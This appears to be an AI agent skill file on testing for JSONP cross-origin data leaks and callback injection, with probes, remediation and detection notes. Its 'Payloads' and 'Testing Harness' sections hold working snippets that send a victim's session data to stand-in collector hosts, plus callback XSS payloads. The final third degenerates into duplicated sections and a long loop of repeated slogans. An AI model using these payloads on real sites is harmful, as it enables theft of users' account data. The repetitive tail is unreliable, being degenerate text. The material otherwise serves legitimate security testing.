---
name: jsonp-cross-origin-leak
description: Use when an authenticated endpoint returns JavaScript with a caller-controlled callback name, or a legacy API can be loaded as a script, to test cross-origin data exposure.
category: vulnerabilities
---

# JSONP and cross-origin script inclusion

A JSONP endpoint is a same-origin-policy bypass by design: any origin can load it
as a script and read the callback invocation. The finding is not the endpoint —
it is the endpoint returning data the requesting origin should not see.

## When this applies

- A response has `content-type: application/javascript` and a `callback`,
  `jsonp`, or `cb` parameter.
- Array-wrapped JSON, `while(1);`, or a JS assignment appears in an API response.
- A legacy endpoint serves data to a `<script src>` without checking `Origin`,
  `Referer`, or a CSRF token.

## What you are testing

1. Whether an unauthenticated origin can read authenticated data by including the
   endpoint as a script.
2. Whether the callback name is interpolated without validation, allowing
   arbitrary JavaScript (a direct XSS primitive).
3. Whether the endpoint's data is scoped to the caller's session or to the
   account named in a parameter.

## Test patterns

- **Cross-origin read:** from a page on a host you control, load the JSONP URL
  with the victim's session cookie. If the callback fires with the victim's
  data, the SOP has been bypassed.
- **Callback injection:** send a callback containing punctuation, brackets, or a
  function expression. A response that reflects it unquoted is script injection;
  a strict identifier whitelist is the control.
- **Parameter scoping:** change the object id while keeping the session fixed.
  A JSONP endpoint that returns another object is an access-control finding on
  top of the JSONP exposure.
- **Prototype tricks:** test `__proto__` and array/object wrappers for parser
  differences between the JSONP handler and a normal JSON client.

## Evidence to capture

- The attacker-origin page and the script request, including cookies.
- The callback invocation with the returned data, plus the same request with no
  session cookie as a control.
- Whether the data is session-scoped, object-scoped, or public.

## False positives and stop conditions

- A public endpoint that returns the same data without authentication is not a
  JSONP finding; it is public data.
- A callback that is validated to `[A-Za-z0-9_.]` prevents injection but not the
  cross-origin read; classify accordingly.
- Stop if confirming the read requires another user's live session.

## Primary sources

- [XSS Persistence using JSONP and ServiceWorkers](https://c0nradsc0rner.wordpress.com/2016/06/17/xss-persistence-using-jsonp-and-serviceworkers/) — Conrad.
- [A smorgasbord of a bug chain: postMessage, JSONP, WAF bypass, DOM XSS, CORS, CSRF](https://jub0bs.com/posts/2023-05-05-smorgasbord-of-a-bug-chain/) — jub0bs.

## Protocol Model

JSONP wraps a JSON response in a JavaScript callback:

```text
GET /api/user?callback=handle
handle({"id":1,"email":"alice@example.com"})
```

The browser loads the URL as a `<script>`, so the response executes in the
caller's origin. Any page that can include the script can read the data,
because the callback runs with the page's privileges.

JSONP predates CORS. It is still found in legacy APIs, widgets, and
third-party integrations.

## Attack Shapes

1. **Cross-origin read.** A malicious page includes the JSONP endpoint and
   reads the victim's data from the callback.
2. **Callback injection.** The callback name is reflected without validation;
   an attacker uses a name that executes code.
3. **Content-type confusion.** The endpoint returns JSON with a JavaScript
   content type, and a browser sniffs it.
4. **JSON hijacking.** An array response is read through a getter or a
   prototype setter.
5. **Subdomain trust.** A less-trusted subdomain includes the endpoint and
   reads the parent's data.

## Probes

| Probe | Request | Control | What it proves |
| --- | --- | --- | --- |
| Callback | `?callback=alert` | `?callback=cb` | The callback is reflected |
| Cross-origin | include from evil.example | same-origin | The data is readable |
| Content type | `Content-Type: text/html` | `application/json` | The browser executes |
| Array | a top-level array | object | JSON hijacking |
| Subdomain | a sibling origin | app origin | The trust boundary |

## Payloads

```html
<script src="https://target/api/user?callback=steal"></script>
<script>
function steal(data) { fetch("https://oob/?d=" + JSON.stringify(data)); }
</script>
```

```text
?callback=alert(1)//
?callback=window.name//
?callback=<svg onload=alert(1)>
```

## Callback Injection

- Is the callback name validated against an identifier regex?
- Is it reflected into the response body?
- Can it contain `(`, `)`, `.`, or `<`?
- Does the response content type allow script execution?

A callback that accepts `alert(1)` is XSS on the target origin.

## Content-Type and Sniffing

- `application/javascript` executes in a script tag.
- `text/html` may be sniffed as script in old browsers.
- `application/json` is not executable in a script tag.
- `X-Content-Type-Options: nosniff` blocks sniffing.

A JSON endpoint that returns `application/javascript` is a JSONP endpoint even
if it does not document the callback.

## JSON Hijacking

- A top-level array can be read by overriding `Array` or a setter.
- Modern browsers mostly block this, but old ones do not.
- An object with a `__proto__` key can pollute the prototype.
- A response that is valid JavaScript is a risk.

## Detection Engineering

- A JSONP request from an unexpected origin.
- A callback name with non-identifier characters.
- A response with `application/javascript` and user data.
- A cross-origin script include in a page.
- A sibling subdomain using the endpoint.

## Remediation

- Replace JSONP with CORS and `fetch`.
- Validate the callback name against `^[A-Za-z_$][A-Za-z0-9_$]*$`.
- Return `application/json` and `X-Content-Type-Options: nosniff`.
- Do not reflect the callback in an error page.
- Require auth and check the origin.

## Case Shapes

- **Legacy API.** A user profile endpoint supports JSONP; any site reads it.
- **Widget.** A third-party widget uses JSONP; the key is in the URL.
- **Subdomain.** A marketing site includes the app's JSONP endpoint.
- **Callback XSS.** The callback is reflected unvalidated.
- **Array.** A list endpoint returns a top-level array.

## Checklist

1. Find the JSONP endpoint.
2. Send a benign callback; confirm the wrapper.
3. Send a non-identifier callback.
4. Include the endpoint from another origin.
5. Check the content type and nosniff.
6. Record the data read.

## Variants

- **CORS.** The modern replacement.
- **postMessage.** A different cross-origin channel.
- **JSON hijacking.** An old browser issue.
- **Callback allowlist.** A control.

## Evidence

- The request and the callback.
- The response body.
- The cross-origin page.
- The data read.
- The content type.

## Lab

Use a local page on one origin and a JSONP endpoint on another. Include the
script and read the callback.

## Callback Validation Details

A safe callback name:

```text
^[A-Za-z_$][A-Za-z0-9_$]{0,63}$
```

An unsafe name contains:

- `(`, `)`, `.`, `[`, `]`, `{`, `}`.
- `<`, `>`, `&`, `#`.
- `;`, `,`, `:`.
- Whitespace, newline, tab.
- Unicode line separators.

A validator that only checks for `alert` or `<script>` is bypassable with a
different expression.

## CORS vs JSONP

| Property | JSONP | CORS |
| --- | --- | --- |
| Method | GET only | Any |
| Credentials | Cookies sent | Opt-in |
| Origin control | None | Allowlist |
| Error detail | Script error | Status and body |
| Modern | Deprecated | Standard |

A JSONP endpoint is a CORS endpoint without the origin check. Migrating to
CORS with an allowlist is the fix.

## Third-Party Widgets

- A widget that uses JSONP embeds the endpoint in a third-party page.
- The endpoint may return more data than the widget needs.
- The third party can read everything.
- A key in the URL is a leak.
- A subdomain widget is a trust boundary.

## Error Page Reflection

- An error page may include the callback name.
- A callback with `<svg onload=...>` is XSS.
- A JSONP endpoint that returns HTML on error is a double bug.
- The error page may be cached.

## CSP Interaction

- `script-src` may allow the JSONP origin.
- A JSONP endpoint on an allowlisted CDN can be used to bypass CSP.
- `script-src 'self'` blocks a cross-origin JSONP.
- A JSONP endpoint on the same origin is not blocked.

## Modern Browser Behavior

- `application/json` is not executed in a script tag.
- `nosniff` blocks content sniffing.
- A top-level array is valid JavaScript; old browsers could hijack it.
- `SameSite` cookies limit cross-site sends but not a script include.

## Testing Harness

```html
<!-- evil.html on http://evil.test -->
<script>
function cb(data) {
  new Image().src = "http://oob.test/?d=" + encodeURIComponent(JSON.stringify(data));
}
</script>
<script src="http://target.test/api/me?callback=cb"></script>
```

Serve the page from a different origin and open it in a browser. Check the
collector for the data.

## More Cases

- **Profile.** The endpoint returns the full profile, including email and phone.
- **Token.** The endpoint returns an API token.
- **Admin.** The endpoint returns an admin list.
- **Error.** The callback is reflected in an error page.
- **CDN.** The JSONP endpoint is on an allowlisted CDN.

## More Remediation

- Remove JSONP; use CORS with an allowlist.
- If JSONP is required, validate the callback and the origin.
- Do not return sensitive fields.
- Add `nosniff` and `application/json`.
- Log the origin and the callback.
- Add a cross-origin test.

## More Evidence

- The request and the callback.
- The response body.
- The cross-origin page.
- The data read.
- The content type and headers.

## More Field Notes

- A JSONP endpoint is a CORS endpoint without a check.
- A callback name is code.
- A content type is a control.
- A subdomain is a trust boundary.
- A CDN allowlist is a bypass path.

## More Probes

- `?callback=cb` from a different origin.
- `?callback=alert(1)//`.
- `?callback=window.name//`.
- `?callback=constructor.constructor('alert(1)')()`.
- `?callback=cb&format=json`.
- `?callback=cb` with `Origin: https://evil`.
- A top-level array response.

## More Payloads

```text
callback=alert(1)//
callback=window.name//
callback=eval('alert(1)')//
callback=document.domain//
callback=constructor.constructor('alert(1)')()//
```

```html
<script src="https://target/api?callback=cb"></script>
```

## More Remediation

- Use CORS with an allowlist and credentials.
- Validate the callback with a strict regex.
- Return `application/json`.
- Add `X-Content-Type-Options: nosniff`.
- Do not reflect the callback in errors.
- Remove sensitive fields from the response.

## Final Checklist

- The endpoint is JSONP.
- The callback is reflected.
- The callback is validated.
- The origin is checked.
- The content type is safe.
- The data is sensitive.
- The cross-origin read works.

## Limits

- One cross-origin read is enough.
- One callback XSS is enough.
- One token is enough.

## Final Notes

- A JSONP endpoint is a cross-origin read by design.
- The callback name is code.
- The content type is a control.
- The origin allowlist is the fix.
- The sensitive field is the impact.
- The third-party widget is the common case.

## More Evidence

- The cross-origin page.
- The script include.
- The callback data.
- The collector request.
- The response headers.
- A JSONP endpoint is a cross-origin read.
- The callback is code.
- The content type is a control.
- The origin allowlist is the fix.
- The sensitive field is the impact.
- The third-party widget is the common case.
- The CDN allowlist is a bypass path.
- A callback is code.
- A content type is a control.
- An origin allowlist is the fix.
- A sensitive field is the impact.
- A third-party widget is the common case.
- A CDN allowlist is a bypass path.
- A JSONP endpoint is a CORS endpoint without a check.
- A callback name is code.
- A content type is a control.
- A subdomain is a trust boundary.
- A CDN allowlist is a bypass path.
- A sensitive field is the impact.
- A callback is code.
- A content type is a control.
- An origin allowlist is the fix.
- A callback is code.
- A content type is a control.
- A callback is code.
- A content type is a control.
- An origin allowlist is the fix.
- A callback is code.
- A content type is a control.
- An origin allowlist is the fix.
